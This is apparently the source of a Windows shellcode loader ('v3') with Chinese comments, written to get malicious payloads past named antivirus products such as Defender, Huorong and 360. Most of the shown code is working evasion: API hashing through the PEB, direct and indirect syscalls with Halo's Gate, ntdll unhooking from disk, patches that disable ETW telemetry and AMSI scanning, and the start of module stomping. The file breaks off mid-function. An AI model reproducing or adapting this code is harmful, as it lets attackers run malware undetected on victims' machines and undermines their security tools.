/*
 * loader.cpp -- Shellcode 加载器 v3 (Windows x86/x64)
 *
 * 用法:
 *   文件传参版:  loader.exe <payload> [direct|fiber|callback]
 *   内嵌版:      <payload>.exe [direct|fiber|callback]
 *
 * v3 相对 v2 的改进 (针对"进程在解密阶段被杀"):
 *   [V3-1] 直接系统调用: NtAllocateVirtualMemory / NtProtectVirtualMemory
 *          用运行期构造的 syscall stub 执行, 绕过火绒/Defender 的 ntdll 用户态钩子
 *          SSN 解析: 先扫 stub 的 B8 xx xx xx xx 0F 05, 失败则用 Halo's Gate 邻居推导
 *   [V3-2] 原地解密: 先分配目标内存, 再把 payload 直接解到目标内存里,
 *          不再产生额外的"明文堆副本", 缩短明文暴露窗口
 *   [V3-3] 执行前随机抖动延迟, 打断 解密->执行 的时序关联
 *   [V3-4] 分步日志 (每步单独一行), 被杀时能精确定位到哪一步
 *   [V3-5] syscall 失败自动回退 kernel32, 不会因 SSN 取错而失效
 *
 * 免杀技术: [T1]UUID混淆 [T2]PEB+DJB2 [T3]Fiber [T4]回调 [T5]RW->RX
 *           [T6]反调试/反沙箱 [T7]无敏感命名 [T8]payload分离
 */

#define WIN32_LEAN_AND_MEAN
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdarg.h>
#include <tlhelp32.h>

typedef LONG NTSTATUS_T;            /* 自备 NTSTATUS, 避免依赖 winternl.h */
typedef NTSTATUS_T (WINAPI *fnNtAlloc)(HANDLE, PVOID *, ULONG_PTR, PSIZE_T, ULONG, ULONG);
typedef NTSTATUS_T (WINAPI *fnNtProt)(HANDLE, PVOID *, PSIZE_T, ULONG, PULONG);

extern "C" { extern int __argc; extern char **__argv; }   /* GUI 模式取命令行 */

#if defined(ENC_UUID)
extern "C" const char *g_embed_uuids[];
extern "C" const unsigned int g_embed_uuid_count;
extern "C" const unsigned int g_embed_uuid_len;
extern "C" const unsigned char g_embed_key;
#elif defined(ENC_B64) || defined(ENC_B32)
extern "C" const char *g_parts[];
extern "C" const unsigned int g_parts_n;
extern "C" const unsigned int g_embed_len;
extern "C" const unsigned char g_embed_key;
#elif defined(ENC_CHUNK)
extern "C" const unsigned char *g_chunks[];
extern "C" const unsigned int g_chunk_lens[];
extern "C" const unsigned char g_chunk_keys[];
extern "C" const unsigned char g_chunk_flags[];
extern "C" const unsigned int g_chunk_n;
extern "C" const unsigned int g_embed_len;
#elif defined(ENC_RAW)
extern "C" const unsigned char g_embed_data[];
extern "C" const unsigned int  g_embed_len;
extern "C" const unsigned char g_embed_key;
#elif defined(USE_REMOTE)
extern "C" const char *g_remote_url;
extern "C" const unsigned char g_embed_key;
#endif

#if defined(ENC_B32)
extern "C" const char g_b32_alpha[33];
#endif

#if defined(HARDEN_STOMP)
extern "C" const char *g_stomp_dll;   /* 用于模块踩踏的白 DLL 名 */
#endif

#if defined(ENC_CHACHA)
extern "C" const unsigned char g_chacha_key[32];
extern "C" const unsigned char g_chacha_nonce[12];
#endif

/* 防呆: 无控制台的 GUI 版必须是"内嵌/远程"模式。
 * 否则会掉进"文件传参"分支, 运行时因缺参数直接 return 2 — 表现为"双击没反应"。 */
#if defined(GUI_MODE) && !defined(ENC_UUID) && !defined(ENC_B64) && \
    !defined(ENC_B32) && !defined(ENC_CHUNK) && !defined(ENC_RAW) && \
    !defined(USE_REMOTE)
#error "GUI 版缺少编码宏(ENC_*): 会被误编译成文件传参模式, 运行即退出"
#endif

/* ===================================================================== *
 *  日志                                                                 *
 * ===================================================================== */
static FILE *g_log = NULL;

static void log_open(void) { g_log = NULL; } /* log disabled */

static void logf_(const char *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt); vprintf(fmt, ap); va_end(ap);
    printf("\n"); fflush(stdout);
    if (g_log) {
        va_start(ap, fmt); vfprintf(g_log, fmt, ap); va_end(ap);
        fputc('\n', g_log); fflush(g_log);
    }
}

typedef int (WINAPI *pMessageBoxA)(HWND, LPCSTR, LPCSTR, UINT);
static pMessageBoxA g_mb = NULL;

static void fatal(const char *msg)
{
    logf_("[FATAL] %s", msg);
    if (g_mb) {
#if defined(SHOW_ERRORS)
        g_mb(NULL, msg, "loader", MB_ICONERROR | MB_SETFOREGROUND);
#elif defined(GUI_MODE)
        /* GUI 版默认静默(不弹框), 需要时设 LDR_MSG=1 */
        char e[4] = {0};
        if (GetEnvironmentVariableA("LDR_MSG", e, sizeof(e)) && e[0] == '1')
            g_mb(NULL, msg, "loader", MB_ICONERROR | MB_SETFOREGROUND);
#else
        g_mb(NULL, msg, "loader", MB_ICONERROR | MB_SETFOREGROUND);
#endif
    }
    exit(1);
}

/* ===================================================================== *
 *  动态验证协议 (MacLoader verify)                                      *
 *                                                                       *
 *  LDR_VERIFY_MARKER=<path> : 在「解密完成、准备执行」时写这个文件       *
 *  LDR_VERIFY_ONLY=1       : 写完标记就返回, 不执行 payload            *
 *                                                                       *
 * 这样验证的是 loader 链路（解码/解密/分配/保护/反分析），不会引爆载荷。 *
 * ===================================================================== */
static int verify_marker_path(char *out, DWORD cap)
{
    DWORD n = GetEnvironmentVariableA("LDR_VERIFY_MARKER", out, cap);
    return (n > 0 && n < cap);
}

static void verify_trace(const char *stage)
{
    char path[MAX_PATH];
    if (!verify_marker_path(path, sizeof(path))) return;
    HANDLE h = CreateFileA(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                           FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return;
    DWORD w = 0;
    WriteFile(h, stage, (DWORD)strlen(stage), &w, NULL);
    CloseHandle(h);
    printf("VERIFY_OK %s\n", stage);
    fflush(stdout);
}

static int verify_only(void)
{
    char v[4] = {0};
    return GetEnvironmentVariableA("LDR_VERIFY_ONLY", v, sizeof(v)) && v[0] == '1';
}

/* ===================================================================== *
 *  PEB / DJB2  (T2)                                                     *
 * ===================================================================== */
typedef struct _USTR { USHORT Length; USHORT MaximumLength; PWSTR Buffer; } USTR;

typedef struct _LDR_ENTRY {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    USTR  FullDllName;
    USTR  BaseDllName;
} LDR_ENTRY;

typedef struct _PEB_LDR {
    ULONG Length;
    BOOLEAN Initialized;
    PVOID SsHandle;
    LIST_ENTRY InLoadOrderModuleList;
    LIST_ENTRY InMemoryOrderModuleList;
    LIST_ENTRY InInitializationOrderModuleList;
} PEB_LDR;

typedef struct _PEB_T {
    BYTE  Reserved1[2];
    BYTE  BeingDebugged;
    BYTE  Reserved2[1];
    PVOID Reserved3[2];
    PEB_LDR *Ldr;
} PEB_T;

static PEB_T *get_peb(void)
{
#if defined(_MSC_VER)
  #ifdef _WIN64
    return (PEB_T *)__readgsqword(0x60);
  #else
    return (PEB_T *)__readfsdword(0x30);
  #endif
#else
  #ifdef _WIN64
    PEB_T *p; __asm__("movq %%gs:0x60, %0" : "=r"(p)); return p;
  #else
    PEB_T *p; __asm__("movl %%fs:0x30, %0" : "=r"(p)); return p;
  #endif
#endif
}

static DWORD djb2(const char *s)
{
    DWORD h = 5381;
    while (*s) {
        unsigned char c = (unsigned char)*s++;
        if (c >= 'A' && c <= 'Z') c += 32;
        h = ((h << 5) + h) + c;
    }
    return h;
}

static DWORD djb2w(const WCHAR *s)
{
    DWORD h = 5381;
    while (*s) {
        WCHAR c = *s++;
        if (c >= L'A' && c <= L'Z') c += 32;
        h = ((h << 5) + h) + (unsigned char)(c & 0xFF);
    }
    return h;
}

static HMODULE mod_by_hash(DWORD name_hash)
{
    PEB_T *peb = get_peb();
    if (!peb || !peb->Ldr) return NULL;
    LIST_ENTRY *head = &peb->Ldr->InLoadOrderModuleList;
    for (LIST_ENTRY *e = head->Flink; e != head; e = e->Flink) {
        LDR_ENTRY *ent = (LDR_ENTRY *)e;
        if (ent->BaseDllName.Buffer && djb2w(ent->BaseDllName.Buffer) == name_hash)
            return (HMODULE)ent->DllBase;
    }
    return NULL;
}

static FARPROC api_by_hash(HMODULE mod, DWORD name_hash)
{
    if (!mod) return NULL;
    BYTE *base = (BYTE *)mod;
    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)base;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return NULL;
    IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS *)(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return NULL;
    IMAGE_DATA_DIRECTORY *dir =
        &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!dir->VirtualAddress) return NULL;
    IMAGE_EXPORT_DIRECTORY *exp = (IMAGE_EXPORT_DIRECTORY *)(base + dir->VirtualAddress);
    DWORD *names = (DWORD *)(base + exp->AddressOfNames);
    WORD  *ords  = (WORD  *)(base + exp->AddressOfNameOrdinals);
    DWORD *funcs = (DWORD *)(base + exp->AddressOfFunctions);
    for (DWORD i = 0; i < exp->NumberOfNames; i++) {
        const char *fn = (const char *)(base + names[i]);
        if (djb2(fn) == name_hash)
            return (FARPROC)(base + funcs[ords[i]]);
    }
    return NULL;
}

#define R(mod, fn) api_by_hash(mod, djb2(fn))

/* 取模块全路径 (PEB LDR FullDllName) */
static const WCHAR *mod_full_path(DWORD name_hash)
{
    PEB_T *peb = get_peb();
    if (!peb || !peb->Ldr) return NULL;
    LIST_ENTRY *head = &peb->Ldr->InLoadOrderModuleList;
    for (LIST_ENTRY *e = head->Flink; e != head; e = e->Flink) {
        LDR_ENTRY *ent = (LDR_ENTRY *)e;
        if (ent->BaseDllName.Buffer && djb2w(ent->BaseDllName.Buffer) == name_hash)
            return ent->FullDllName.Buffer;
    }
    return NULL;
}

/* ===================================================================== *
 *  [V3-1] 直接系统调用 (x64)                                            *
 * ===================================================================== */
static BYTE *g_nt = NULL;      /* ntdll base */
static BYTE *g_alloc_stub = NULL;
static BYTE *g_prot_stub  = NULL;
static BYTE *g_gadget     = NULL;   /* ntdll 内的 syscall;ret gadget */

/* 从 syscall stub 里读 SSN: 48 8B D1 / 4C 8B D1 ... B8 <ssn> 0F 05 */
static LONG ssn_from_stub(BYTE *fn)
{
    for (int i = 0; i <= 28; i++)
        if (fn[i] == 0xB8 && fn[i + 5] == 0x0F && fn[i + 6] == 0x05)
            return *(LONG *)(fn + i + 1);
    return -1;
}

static int cmp_rva(const void *a, const void *b)
{
    DWORD x = *(const DWORD *)a, y = *(const DWORD *)b;
    return (x > y) - (x < y);
}

/* Halo's Gate: ntdll 按地址排序时 SSN 单调递增, 用已知邻居 + 序号差补偿 */
static LONG ssn_halos_gate(BYTE *base, BYTE *target)
{
    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)base;
    IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS *)(base + dos->e_lfanew);
    IMAGE_DATA_DIRECTORY *d =
        &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    IMAGE_EXPORT_DIRECTORY *exp = (IMAGE_EXPORT_DIRECTORY *)(base + d->VirtualAddress);
    DWORD *funcs = (DWORD *)(base + exp->AddressOfFunctions);
    DWORD n = exp->NumberOfFunctions;
    if (n == 0 || n > 8192) return -1;

    DWORD *rva = (DWORD *)malloc(n * sizeof(DWORD));
    if (!rva) return -1;
    DWORD m = 0;
    for (DWORD i = 0; i < n; i++) if (funcs[i]) rva[m++] = funcs[i];
    if (m < 3) { free(rva); return -1; }
    qsort(rva, m, sizeof(DWORD), cmp_rva);

    DWORD trva = (DWORD)(target - base);
    LONG found = -1;
    LONG tpos = -1;
    for (DWORD i = 0; i < m; i++) if (rva[i] == trva) { tpos = (LONG)i; break; }
    if (tpos >= 0) {
        LONG known_pos = -1, known_ssn = -1;
        for (LONG j = tpos - 1; j >= 0; j--) {
            LONG s = ssn_from_stub(base + rva[j]);
            if (s >= 0) { known_pos = j; known_ssn = s; break; }
        }
        if (known_pos < 0)
            for (LONG j = tpos + 1; j < (LONG)m; j++) {
                LONG s = ssn_from_stub(base + rva[j]);
                if (s >= 0) { known_pos = j; known_ssn = s; break; }
            }
        if (known_pos >= 0) found = known_ssn + (tpos - known_pos);
    }
    free(rva);
    return found;
}

/* 构造 syscall stub
 *   直连: 4C 8B D1 | B8 <ssn> | 0F 05 | C3
 *   间接: 4C 8B D1 | B8 <ssn> | FF 25 00 00 00 00 | <gadget64>
 *         (jmp 到 ntdll 内部的 syscall;ret, 使 syscall 指令来源合法) */
static BYTE *make_stub(LONG ssn, HMODULE k32)
{
    if (ssn < 0) return NULL;
    typedef LPVOID (WINAPI *pVA)(LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL   (WINAPI *pVP)(LPVOID, SIZE_T, DWORD, PDWORD);
    pVA va = (pVA)R(k32, "VirtualAlloc");
    pVP vp = (pVP)R(k32, "VirtualProtect");
    if (!va) return NULL;
    /* 先按 RW 分配写入, 写完再翻成 RX。
     * 旧实现直接以 RWX 分配 32 字节并手写 B8 <ssn> 0F 05 C3 ——
     * "小块 RWX + 手写 syscall 序列" 是 direct syscall 的经典检测特征。 */
    BYTE *m = (BYTE *)va(NULL, 32, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!m) return NULL;
    m[0] = 0x4C; m[1] = 0x8B; m[2] = 0xD1;          /* mov r10, rcx */
    m[3] = 0xB8;                                     /* mov eax, imm32 */
    *(DWORD *)(m + 4) = (DWORD)ssn;
#ifdef HARDEN_INDIRECT
    if (g_gadget) {
        m[8] = 0xFF; m[9] = 0x25;                    /* jmp qword ptr [rip+0] */
        m[10] = 0; m[11] = 0; m[12] = 0; m[13] = 0;
        *(void **)(m + 14) = (void *)g_gadget;
    } else
#endif
    {
        m[8] = 0x0F; m[9] = 0x05;                    /* syscall */
        m[10] = 0xC3;                                /* ret */
    }
    if (vp) {
        DWORD old = 0;
        vp(m, 32, PAGE_EXECUTE_READ, &old);
    }
    return m;
}

static LONG resolve_ssn(const char *name)
{
    BYTE *fn = (BYTE *)api_by_hash((HMODULE)g_nt, djb2(name));
    if (!fn) return -1;
    LONG s = ssn_from_stub(fn);
    if (s >= 0) return s;
    return ssn_halos_gate(g_nt, fn);
}

/* --------------------------------------------------------------------- *
 *  [E6] 磁盘版 SSN 解析                                                  *
 *  内存里的 ntdll 被 360 之类改过时, 上面的扫描会全部失败,                 *
 *  这时改从"磁盘上的干净 ntdll"读 stub 拿 SSN.                           *
 * --------------------------------------------------------------------- */
#if defined(_WIN64) && defined(HARDEN_DISKSSN)
/* 把 ntdll 文件读进内存 (原样文件布局, 非映像布局) */
static BYTE *read_ntdll_file(HMODULE k32, DWORD *out_size)
{
    typedef HANDLE (WINAPI *fnCreateFileW)(LPCWSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
    typedef BOOL   (WINAPI *fnReadFile)(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);
    typedef BOOL   (WINAPI *fnCloseHandle)(HANDLE);
    typedef BOOL   (WINAPI *fnGetFileSizeEx)(HANDLE, PLARGE_INTEGER);
    fnCreateFileW   cF = (fnCreateFileW)R(k32, "CreateFileW");
    fnReadFile      rF = (fnReadFile)R(k32, "ReadFile");
    fnCloseHandle   cH = (fnCloseHandle)R(k32, "CloseHandle");
    fnGetFileSizeEx gS = (fnGetFileSizeEx)R(k32, "GetFileSizeEx");
    if (!cF || !rF || !cH || !gS) return NULL;
    const WCHAR *path = mod_full_path(djb2("ntdll.dll"));
    if (!path) return NULL;
    HANDLE h = cF(path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return NULL;
    LARGE_INTEGER li; li.QuadPart = 0;
    gS(h, &li);
    if (li.QuadPart <= 0 || li.QuadPart > (64 << 20)) { cH(h); return NULL; }
    BYTE *buf = (BYTE *)malloc((size_t)li.QuadPart);
    if (!buf) { cH(h); return NULL; }
    DWORD got = 0;
    rF(h, buf, (DWORD)li.QuadPart, &got, NULL);
    cH(h);
    if (got < 0x1000) { free(buf); return NULL; }
    *out_size = got;
    return buf;
}

/* 文件布局下 RVA -> 文件偏移 */
static DWORD rva2off(BYTE *img, DWORD rva)
{
    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)img;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return rva;
    IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS *)(img + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return rva;
    IMAGE_SECTION_HEADER *s = IMAGE_FIRST_SECTION(nt);
    for (int i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        DWORD va = s[i].VirtualAddress;
        DWORD vs = s[i].Misc.VirtualSize ? s[i].Misc.VirtualSize : s[i].SizeOfRawData;
        if (rva >= va && rva < va + vs)
            return s[i].PointerToRawData + (rva - va);
    }
    return rva;
}

/* 在文件映像里按哈希找导出函数, 返回文件内指针 */
static BYTE *file_export(BYTE *img, DWORD name_hash)
{
    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)img;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return NULL;
    IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS *)(img + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return NULL;
    IMAGE_DATA_DIRECTORY *dir =
        &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!dir->VirtualAddress) return NULL;

    IMAGE_EXPORT_DIRECTORY *exp =
        (IMAGE_EXPORT_DIRECTORY *)(img + rva2off(img, dir->VirtualAddress));
    DWORD *names = (DWORD *)(img + rva2off(img, exp->AddressOfNames));
    WORD  *ords  = (WORD  *)(img + rva2off(img, exp->AddressOfNameOrdinals));
    DWORD *funcs = (DWORD *)(img + rva2off(img, exp->AddressOfFunctions));
    for (DWORD i = 0; i < exp->NumberOfNames; i++) {
        const char *fn = (const char *)(img + rva2off(img, names[i]));
        if (djb2(fn) == name_hash)
            return img + rva2off(img, funcs[ords[i]]);
    }
    return NULL;
}

/* 从磁盘映像解析 SSN (含邻居推导兜底) */
static LONG resolve_ssn_disk(const char *name, HMODULE k32)
{
    DWORD sz = 0;
    BYTE *img = read_ntdll_file(k32, &sz);
    if (!img) { logf_("[E6] 读取磁盘 ntdll 失败"); return -1; }
    LONG s = -1;
    BYTE *fn = file_export(img, djb2(name));
    if (fn) {
        s = ssn_from_stub(fn);
        if (s < 0) {
            /* 邻居推导: 遍历所有导出, 按函数 RVA 排序后补偿 */
            IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)img;
            IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS *)(img + dos->e_lfanew);
            IMAGE_DATA_DIRECTORY *d =
                &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
            IMAGE_EXPORT_DIRECTORY *exp =
                (IMAGE_EXPORT_DIRECTORY *)(img + rva2off(img, d->VirtualAddress));
            DWORD *funcs = (DWORD *)(img + rva2off(img, exp->AddressOfFunctions));
            DWORD n = exp->NumberOfFunctions;
            if (n && n <= 8192) {
                DWORD *rva = (DWORD *)malloc(n * sizeof(DWORD));
                if (rva) {
                    DWORD m = 0;
                    for (DWORD i = 0; i < n; i++) if (funcs[i]) rva[m++] = funcs[i];
                    qsort(rva, m, sizeof(DWORD), cmp_rva);
                    DWORD trva = (DWORD)((fn - img));   /* 已经是文件偏移, 用偏移比对 */
                    LONG tpos = -1;
                    for (DWORD i = 0; i < m; i++)
                        if (rva2off(img, rva[i]) == trva) { tpos = (LONG)i; break; }
                    if (tpos >= 0) {
                        for (LONG j = tpos - 1; j >= 0; j--) {
                            LONG ns = ssn_from_stub(img + rva2off(img, rva[j]));
                            if (ns >= 0) { s = ns + (tpos - j); break; }
                        }
                        if (s < 0)
                            for (LONG j = tpos + 1; j < (LONG)m; j++) {
                                LONG ns = ssn_from_stub(img + rva2off(img, rva[j]));
                                if (ns >= 0) { s = ns - (j - tpos); break; }
                            }
                    }
                    free(rva);
                }
            }
        }
    }
    free(img);
    return s;
}
#endif /* _WIN64 && HARDEN_DISKSSN */

/* ===================================================================== *
 *  payload 读取 / 解析 (文件传参版)                                     *
 * ===================================================================== */
/* ===================================================================== *
 *  [E] 免杀增强层 (针对 360 等强行为引擎)                               *
 *      E1 ntdll 脱钩   E2 ETW 屏蔽   E3 间接系统调用   E4 模块踩踏      *
 * ===================================================================== */

#if defined(HARDEN_UNHOOK) || defined(HARDEN_ETW) || defined(HARDEN_INDIRECT) || defined(HARDEN_STOMP)
/* 解析 PE 节表 */
static IMAGE_SECTION_HEADER *pe_sections(BYTE *base, int *count)
{
    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)base;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) { *count = 0; return NULL; }
    IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS *)(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) { *count = 0; return NULL; }
    *count = nt->FileHeader.NumberOfSections;
    return (IMAGE_SECTION_HEADER *)((BYTE *)&nt->OptionalHeader +
                                    nt->FileHeader.SizeOfOptionalHeader);
}
#endif

#if defined(HARDEN_UNHOOK)
/* [E1] 用磁盘上的干净 ntdll 覆盖内存中 ntdll 的 .text, 抹掉杀软的 inline hook */
static int unhook_ntdll(BYTE *ntdll, HMODULE k32)
{
    typedef HANDLE (WINAPI *fnCreateFileW)(LPCWSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
    typedef BOOL   (WINAPI *fnReadFile)(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);
    typedef BOOL   (WINAPI *fnCloseHandle)(HANDLE);
    typedef BOOL   (WINAPI *fnGetFileSizeEx)(HANDLE, PLARGE_INTEGER);
    typedef LPVOID (WINAPI *fnVirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL   (WINAPI *fnVirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);

    fnCreateFileW     cFile = (fnCreateFileW)R(k32, "CreateFileW");
    fnReadFile        rFile = (fnReadFile)R(k32, "ReadFile");
    fnCloseHandle     cHnd  = (fnCloseHandle)R(k32, "CloseHandle");
    fnGetFileSizeEx   gSize = (fnGetFileSizeEx)R(k32, "GetFileSizeEx");
    fnVirtualAlloc    vAll  = (fnVirtualAlloc)R(k32, "VirtualAlloc");
    fnVirtualProtect  vProt = (fnVirtualProtect)R(k32, "VirtualProtect");
    if (!cFile || !rFile || !cHnd || !gSize || !vAll || !vProt) return 0;

    const WCHAR *path = mod_full_path(djb2("ntdll.dll"));
    if (!path) { logf_("[E1] ntdll 路径获取失败"); return 0; }

    HANDLE h = cFile(path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) { logf_("[E1] 打开 ntdll 失败"); return 0; }
    LARGE_INTEGER sz; sz.QuadPart = 0;
    gSize(h, &sz);
    if (sz.QuadPart <= 0 || sz.QuadPart > (64 << 20)) { cHnd(h); return 0; }
    LPVOID disk = vAll(NULL, (SIZE_T)sz.QuadPart, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!disk) { cHnd(h); return 0; }
    DWORD got = 0;
    rFile(h, disk, (DWORD)sz.QuadPart, &got, NULL);
    cHnd(h);
    if (got < 0x1000) return 0;

    /* 磁盘映像里找 .text */
    int dn = 0;
    IMAGE_SECTION_HEADER *ds = pe_sections((BYTE *)disk, &dn);
    if (!ds) return 0;
    for (int i = 0; i < dn; i++) {
        if (ds[i].Name[0] != '.') continue;
        if (!(ds[i].Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;
        BYTE *dst = ntdll + ds[i].VirtualAddress;
        SIZE_T n = ds[i].SizeOfRawData;
        DWORD old = 0;
        if (!vProt(dst, n, PAGE_EXECUTE_READWRITE, &old)) continue;
        memcpy(dst, (BYTE *)disk + ds[i].PointerToRawData, n);
        vProt(dst, n, old, &old);
    }
    logf_("[E1] ntdll .text 已从磁盘还原");
    return 1;
}
#endif

#if defined(HARDEN_ETW)
/* [E2] 把 EtwEventWrite 改成 ret, 切断 ETW 遥测 */
static int patch_etw(BYTE *ntdll, HMODULE k32)
{
    typedef BOOL (WINAPI *fnVirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);
    fnVirtualProtect vProt = (fnVirtualProtect)R(k32, "VirtualProtect");
    if (!vProt) return 0;
    BYTE *p = (BYTE *)api_by_hash((HMODULE)ntdll, djb2("EtwEventWrite"));
    if (!p) { logf_("[E2] EtwEventWrite 未找到"); return 0; }
    DWORD old = 0;
    if (!vProt(p, 1, PAGE_EXECUTE_READWRITE, &old)) return 0;
    p[0] = 0xC3;                          /* ret */
    vProt(p, 1, old, &old);
    logf_("[E2] EtwEventWrite 已屏蔽");
    return 1;
}
#endif

#if defined(HARDEN_ETWTI)
/* [E2b] ETW-TI: 把 ETW 写入族函数全部改成 ret。
 *
 * 只 patch 函数导出，不碰 EtwThreatIntProvRegHandle 这类数据导出 ——
 * 把数据当代码改会直接崩。text 段写保护失败就跳过。 */
static int patch_etwti(BYTE *ntdll, HMODULE k32)
{
    typedef BOOL (WINAPI *fnVirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);
    fnVirtualProtect vProt = (fnVirtualProtect)R(k32, "VirtualProtect");
    if (!vProt) return 0;

    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)ntdll;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return 0;
    IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS *)(ntdll + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return 0;
    DWORD exp_rva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    if (!exp_rva) return 0;
    IMAGE_EXPORT_DIRECTORY *exp = (IMAGE_EXPORT_DIRECTORY *)(ntdll + exp_rva);
    DWORD *names = (DWORD *)(ntdll + exp->AddressOfNames);
    WORD *ords = (WORD *)(ntdll + exp->AddressOfNameOrdinals);
    DWORD *funcs = (DWORD *)(ntdll + exp->AddressOfFunctions);
    static const char *targets[] = {
        "EtwEventWrite", "EtwEventWriteEx", "EtwEventWriteFull",
        "EtwEventWriteString", "EtwEventWriteTransfer",
        "EtwEventActivityIdControl", "EtwEventRegister",
    };
    int patched = 0;
    for (DWORD i = 0; i < exp->NumberOfNames; i++) {
        const char *nm = (const char *)(ntdll + names[i]);
        for (unsigned k = 0; k < sizeof(targets) / sizeof(targets[0]); k++) {
            if (strcmp(nm, targets[k]) != 0) continue;
            BYTE *fn = ntdll + funcs[ords[i]];
            DWORD old = 0;
            if (vProt(fn, 1, PAGE_EXECUTE_READWRITE, &old)) {
                fn[0] = 0xC3;
                vProt(fn, 1, old, &old);
                patched++;
            }
            break;
        }
    }
    logf_("[E2b] ETW-TI patched %d function(s)", patched);
    return patched > 0;
}
#endif

#if defined(HARDEN_AMSI)
/* [E2c] AMSI: AmsiScanBuffer 返回 E_INVALIDARG (0x80070057)。
 * 只对加载 .NET/脚本载荷有意义；shellcode 场景可不开。 */
static int patch_amsi(HMODULE k32)
{
    typedef HMODULE (WINAPI *fnLLA)(LPCSTR);
    typedef BOOL (WINAPI *fnVirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);
    fnLLA lla = (fnLLA)R(k32, "LoadLibraryA");
    fnVirtualProtect vProt = (fnVirtualProtect)R(k32, "VirtualProtect");
    if (!lla || !vProt) return 0;
    HMODULE amsi = lla("amsi.dll");
    if (!amsi) { logf_("[E2c] amsi.dll 未加载"); return 0; }
    BYTE *p = (BYTE *)api_by_hash(amsi, djb2("AmsiScanBuffer"));
    if (!p) { logf_("[E2c] AmsiScanBuffer 未找到"); return 0; }
    DWORD old = 0;
    if (!vProt(p, 6, PAGE_EXECUTE_READWRITE, &old)) return 0;
    const BYTE stub[6] = {0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3};
    memcpy(p, stub, sizeof(stub));
    vProt(p, 6, old, &old);
    logf_("[E2c] AmsiScanBuffer 已屏蔽");
    return 1;
}
#endif

#if defined(HARDEN_INDIRECT)
/* [E3] 在 ntdll .text 里找 syscall;ret gadget, 让 syscall 指令本身来自 ntdll */
static BYTE *find_syscall_gadget(BYTE *ntdll)
{
    int n = 0;
    IMAGE_SECTION_HEADER *sec = pe_sections(ntdll, &n);
    if (!sec) return NULL;
    for (int i = 0; i < n; i++) {
        if (!(sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;
        BYTE *p = ntdll + sec[i].VirtualAddress;
        SIZE_T sz = sec[i].Misc.VirtualSize ? sec[i].Misc.VirtualSize : sec[i].SizeOfRawData;
        if (sz > (8 << 20)) sz = 8 << 20;
        for (SIZE_T k = 0; k + 2 < sz; k++)
            if (p[k] == 0x0F && p[k + 1] == 0x05 && p[k + 2] == 0xC3)
                return p + k;
    }
    return NULL;
}
#endif

#if defined(HARDEN_STOMP)
/* [E4] 模块踩踏: 把 payload 写进一个已加载白 DLL 的可执行节 */
static BYTE *stomp_alloc(HMODULE k32, SIZE_T need, SIZE_T *avail)
{
    typedef HMODULE (WINAPI *fnLLA)(LPCSTR);
    typedef BOOL (WINAPI *fnVirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);
    fnLLA lla = (fnLLA)R(k32, "LoadLibraryA");
